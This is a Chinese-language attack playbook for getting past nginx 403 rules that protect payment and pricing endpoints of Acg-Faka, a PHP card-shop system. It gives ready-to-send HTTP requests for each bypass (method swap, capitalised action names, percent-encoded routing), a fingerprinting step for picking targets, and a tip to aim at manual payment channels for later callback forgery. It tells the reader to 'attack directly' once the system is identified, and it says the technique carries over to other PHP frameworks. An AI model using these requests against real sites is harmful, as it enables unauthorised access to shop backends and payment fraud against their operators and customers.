# nginx 「路径精确 + 只拦 POST」类 403 的双维度绕过

## 前置条件
- 目标为 nginx 前置 + PHP 应用（本例 Acg-Faka 3.5.5 / 异次元发卡；路由形如 `/user/api/<Controller>/<action>`，action 段驼峰）。
- nginx 侧存在类似 `location ~ ^/user/api/index/(stock|valuation|pay)$ { if ($request_method = POST) { return 403; } }`
  的加固写法：正则**大小写敏感**（`~` 而非 `~*`）、阻断**只对 POST**。
- 无需任何 Cookie / Token / 登录态。
- 应用层只读 `$_POST` 表单体（不读 query、不读 JSON），所以 GET 能过拦但业务参数无效；带业务参数的请求要 POST。

## 指纹（先确认是不是这套系统）
- 响应头 / JS 里出现 Cookie `ACG-SHOP`，页面资源 `/assets/user/images/...`；
- 路由风格 `/user/api/index/<action>`，action 驼峰（`commodity` / `valuation` / `pay` / `query`）；
- 订单号形如 18 位数字时间串。
→ 判定 Acg-Faka（异次元发卡），然后直接按本文打，不要盲扫。

## 复现请求（TARGET 换成目标域名）

### 0) 基线：确认被拦
```http
POST /user/api/index/pay HTTP/1.1
Host: TARGET
Content-Type: application/x-www-form-urlencoded
Content-Length: 8

itemId=53
```
→ `HTTP/1.1 403 Forbidden`，body 548B 为 nginx 默认页。

### 1) 方法维度绕过：GET 同路径
```http
GET /user/api/index/pay?itemId=53 HTTP/1.1
Host: TARGET
```
→ `200`，返回支付通道表：
```json
{"code":200,"msg":"success","data":[
  {"id":3,"name":"USDT-TRC20 channel0 无手续费","handle":"UsdtManual"},
  {"id":5,"name":"支付宝手续费8%","handle":"Epay"}]}
```
要点：`handle=UsdtManual` 这类**手动通道**没有第三方验签，是后续回调伪造的首选通道；
`Epay` 类走易支付，需要 sign 域分析。

### 2) 大小写维度绕过：POST 只改 action 首字母
```http
POST /user/api/index/Pay HTTP/1.1
Host: TARGET
Content-Type: application/x-www-form-urlencoded

itemId=53
```
→ `200` 同上通道列表。说明 nginx 正则大小写敏感，而 PHP 路由/方法名大小写不敏感。

### 3) 估价接口（带业务参数才有意义）
```http
POST /user/api/index/Valuation HTTP/1.1
Host: TARGET
Content-Type: application/x-www-form-urlencoded

item_id=53&num=1&contact=t@example.com
```
→ `200 {"code":200,"data":{"price":"39.90"}}`
判据：该价格与 `commodity` 列表里 item53 的 price 一致 → 确认到达真实业务逻辑，不是空壳页。

### 4) 库存基线从相邻未加固接口取
```http
POST /user/api/index/commodity HTTP/1.1
Host: TARGET
Content-Type: application/json

{"page":1,"limit":200}
```
→ `200`，69 条商品；逐条 `sum(stock)`=1762（item53=6）。

## 判据三分表
| 响应 | 含义 | 下一步 |
|---|---|---|
| 403 + nginx 默认页（~548B） | 规则仍命中 | 换维度（GET↔POST、大小写）或换编码路由 |
| 200 + JSON（含 code 字段） | 已到应用层 | 正常带业务参数用 |
| 200 + HTML `view-missing` / 软 404 | 规则绕过了，但该 action 不存在 | 不要把软 404 记成接口存在 |

## 常见失败原因
1. **软 404 误判**：`/stock` 这类被封路径在应用层根本不存在（任何写法都返回 `view-missing` 18KB 级页面），
   说明那条 403 封的是不存在的 action，库存只能从 `commodity` 接口取。
2. **GET 带参数无效**：应用只读 `$_POST`，GET 只是用来证明"拦截可绕"，要做业务必须 POST。
3. **Linux 真实目录大小写**：如果变体路径对应磁盘上的真实小写目录（如 `/App/`），大小写变体只过得了 nginx 正则、
   过不了文件系统，会 404 —— 本技巧只适用于"框架路由"而非"静态目录"。
4. **代理污染**：本机有系统代理时 curl 加 `--noproxy '*'`，否则代理错误页会污染 200/403 判定。
5. **另一条路**：若大小写与方法维度都被堵（例如加了 `~*` 或对 GET/POST 都拦），改用
   `POST /index.php?s=%2Fuser%2Fapi%2Findex%2Fvaluation`（内核 `$_GET['s']` 路由 + 百分号编码）绕过按 URI 匹配的规则。

## 同类可迁移面
任何"nginx 按小写路径精确封 + 只拦某方法"的 PHP 站点（ThinkPHP、webman、Acg-Faka、部分自研发卡）都适用。
加固写法的典型缺陷：`location ~ ^/a/b/c$ { if ($request_method = POST) { return 403; } }`，
既没 `~*` 也没覆盖全部方法，等于只做了一半。